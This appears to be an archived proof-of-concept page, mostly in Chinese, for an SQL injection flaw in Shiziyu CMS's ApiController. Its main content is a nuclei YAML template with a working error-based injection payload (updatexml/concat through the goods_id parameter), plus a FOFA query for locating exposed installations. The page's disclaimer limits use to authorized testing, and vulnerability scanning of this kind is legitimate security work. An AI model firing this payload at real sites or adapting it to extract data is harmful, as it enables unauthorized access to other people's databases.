---
title: 'shiziyu-cms-apicontroller-sqli: Shiziyu CMS Api Controller - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Shiziyu CMS Api Controller
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/shiziyu-cms/shiziyu-cms-apicontroller-sqli.yaml
biupoc_url: https://poc.biu.life/ti/KoOAm7Jg2pH1ecHfXK11lxwO8WDet-4FVGN5HF9uUqukiz7fAnMYvVIIbx3xxjy7ZCX-54TyENyjWS2DUbAPlrrnju-lfpLd6aP2csnD0gzkCG3LwD57
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/shiziyu-cms/shiziyu-cms-apicontroller-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS-ApiController.class.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/myh0st/scripts/blob/master/shiziyu-cms-apicontroller-sqli.py
- https://cve.imfht.com/poc_detail/e911603d16478f63e9d987a26a30987665322f45
- https://github.com/emadshanab/goby-poc6/blob/master/ShiziyuCms_ApiController.class.php_SQL_injection.go.json
- https://github.com/SleepingBag945/dddd/releases
---

# shiziyu-cms-apicontroller-sqli: Shiziyu CMS Api Controller - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KoOAm7Jg2pH1ecHfXK11lxwO8WDet-4FVGN5HF9uUqukiz7fAnMYvVIIbx3xxjy7ZCX-54TyENyjWS2DUbAPlrrnju-lfpLd6aP2csnD0gzkCG3LwD57) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Shiziyu CMS Api Controller
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Shiziyu CMS ApiController.class.php parameter filtering is not rigorous, resulting in SQL injection vulnerability.

## PoC

```yaml
id: shiziyu-cms-apicontroller-sqli

info:
  name: Shiziyu CMS Api Controller - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    Shiziyu CMS ApiController.class.php parameter filtering is not rigorous, resulting in SQL injection vulnerability.
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="/seller.php?s=/Public/login"
  tags: sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?s=api/goods_detail&goods_id=1%20and%20updatexml(1,concat(0x7e,md5({{num}}),0x7e),1)"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'c8c605999f3d8352d7bb792cf3fdb25'

      - type: status
        status:
          - 404
# digest: 490a00463044022077f94ac9cc0a8398187eefc566bd3ea918834dbb58d0c54cebdb402942d62a4402205f4cc1a45964f87e2d318b72c2bd203ad8054403826690a124123e657a430c48:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_shiziyu-cms-apicontroller-sqli-shiziyu-cms-api-controller-sql-injection.yaml`](../../pocs/2025/2025_shiziyu-cms-apicontroller-sqli-shiziyu-cms-api-controller-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/shiziyu-cms/shiziyu-cms-apicontroller-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/shiziyu-cms/shiziyu-cms-apicontroller-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS-ApiController.class.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/myh0st/scripts/blob/master/shiziyu-cms-apicontroller-sqli.py
- https://cve.imfht.com/poc_detail/e911603d16478f63e9d987a26a30987665322f45
- https://github.com/emadshanab/goby-poc6/blob/master/ShiziyuCms_ApiController.class.php_SQL_injection.go.json
- https://github.com/SleepingBag945/dddd/releases
